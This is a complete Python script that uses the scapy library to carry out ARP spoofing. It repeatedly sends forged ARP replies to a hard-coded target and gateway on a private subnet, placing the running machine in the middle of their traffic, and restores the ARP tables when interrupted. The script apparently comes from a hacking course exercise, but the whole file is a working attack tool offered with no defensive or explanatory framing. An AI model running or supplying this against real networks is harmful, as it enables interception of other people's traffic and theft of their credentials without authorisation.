#!/usr/bin/env python
import time
import sys
import scapy.all as scapy


def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    # print(arp_request.summary())
    brodcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = brodcast / arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=1, verbose=False)[0]

    return answered_list[0][1].hwsrc


def restore(destinaton_ip, source_ip):
    destinaton_mac = get_mac(destinaton_ip)
    source_mac = get_mac(source_ip)
    packet = scapy.ARP(op=2, pdst=destinaton_ip, hwdst=destinaton_mac, psrc=source_ip, hwsrc=source_mac)
    scapy.send(packet, verbose=False)


target_ip = "192.168.247.137"
gateway_ip = "192.168.247.2"


def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    packets = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.send(packets, verbose=False)


try:
    count = 0
    while True:
        spoof(target_ip,gateway_ip)
        spoof(gateway_ip,target_ip)
        count = count + 2
        print("\r[+] Packet send:" + str(count)),
        sys.stdout.flush()
        time.sleep(2)

except KeyboardInterrupt:
    print("[+] Detected CTRL C ...... Quiting")
    restore(target_ip, gateway_ip)
    restore(gateway_ip, target_ip)
